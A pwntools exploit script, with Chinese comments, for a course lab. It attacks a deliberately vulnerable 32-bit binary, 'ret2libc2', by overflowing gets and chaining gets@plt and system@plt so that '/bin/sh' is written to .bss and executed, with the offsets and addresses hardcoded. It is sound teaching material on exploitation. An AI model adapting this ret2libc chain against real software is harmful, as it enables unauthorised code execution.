#!/usr/bin/env python3
"""实验 05 ret2libc2 利用脚本。

目标: experiments/05_ret2libc2/ret2libc2
      ELF32 i386, 动态链接, No PIE, No canary, NX enabled (GNU_STACK = RW)。

课件第 49-58 页思路: ret2libc1 的二进制里有现成的 "/bin/sh" 字符串, 而
ret2libc2 把它删了 —— strings 只能看到 "no_shell_QQ"。但 system@plt 和
gets@plt 都还在, 因此可以分两步:
  1. 先让 gets 把 "/bin/sh" 写进一个可写位置 (buf2, .bss 中的全局数组);
  2. 再让 system 以 buf2 为参数执行它。

覆盖链 (课件第 56 页"方案 2", 不需要额外的 pop 清理 gadget):

  [padding 0x70][gets@plt][system@plt][buf2][buf2]
        ↑             ↑           ↑       ↑
   main 返回地址   gets 的返回地址  gets 参数  system 参数

执行流:
  main leave;ret -> gets@plt, gets 参数 = 栈上第一个 buf2;
  gets 读入 "/bin/sh" 写到 buf2;
  gets 返回 -> system@plt (ret 弹出 system@plt);
  此时 esp 指向第一个 buf2, system 读 [esp+4] = 第二个 buf2 作为参数;
  system("/bin/sh") 得到 shell。

之所以要两个 buf2: gets 的返回地址 (system@plt) 弹出后, esp 恰好停在
"gets 参数"那个 word 上; system 按 cdecl 从 [esp+4] 取参数, 所以要在
后面再摆一个 buf2 作为 system 的参数。

gdb 实测偏移: buf -> main 返回地址 = 0x70 = 112。
地址: gets@plt=0x08048460, system@plt=0x08048490, buf2=0x0804a080(.bss)。

运行环境: WSL2 Ubuntu 24.04, glibc 2.39, pwntools 4.15.1。
运行方式: python3 exp5.py
非交互验证: python3 verify.py
"""

from pwn import *

context.arch = 'i386'
context.log_level = 'info'

BINARY = './ret2libc2'

OFFSET = 0x70            # 112, buf -> main 返回地址
GETS_PLT = 0x08048460
SYSTEM_PLT = 0x08048490
BUF2 = 0x0804a080         # .bss 全局数组, 100 字节, 可写

# 覆盖链: gets@plt -> system@plt, 参数/返回地址都指向 buf2。
CHAIN = [
    GETS_PLT,    # main 的返回地址
    SYSTEM_PLT,  # gets 的返回地址
    BUF2,        # gets 的参数: 写入 "/bin/sh" 的目标
    BUF2,        # system 的参数: [esp+4]
]


def exploit(p):
    """对已启动的进程 p 完成 ret2libc2, 返回 payload。"""
    p.recvuntil(b'What do you think ?')

    payload = b'A' * OFFSET
    for x in CHAIN:
        payload += p32(x)
    log.info(f'payload = {len(payload)} bytes')

    # 第一次 sendline 触发 main 的 gets 溢出;
    p.sendline(payload)
    # main 返回后进入 gets(buf2), 再送一行 "/bin/sh" 写入 buf2。
    p.sendline(b'/bin/sh')
    return payload


def main():
    p = process(BINARY)
    exploit(p)
    # gets 返回后进入 system('/bin/sh')。
    p.interactive()


if __name__ == '__main__':
    main()
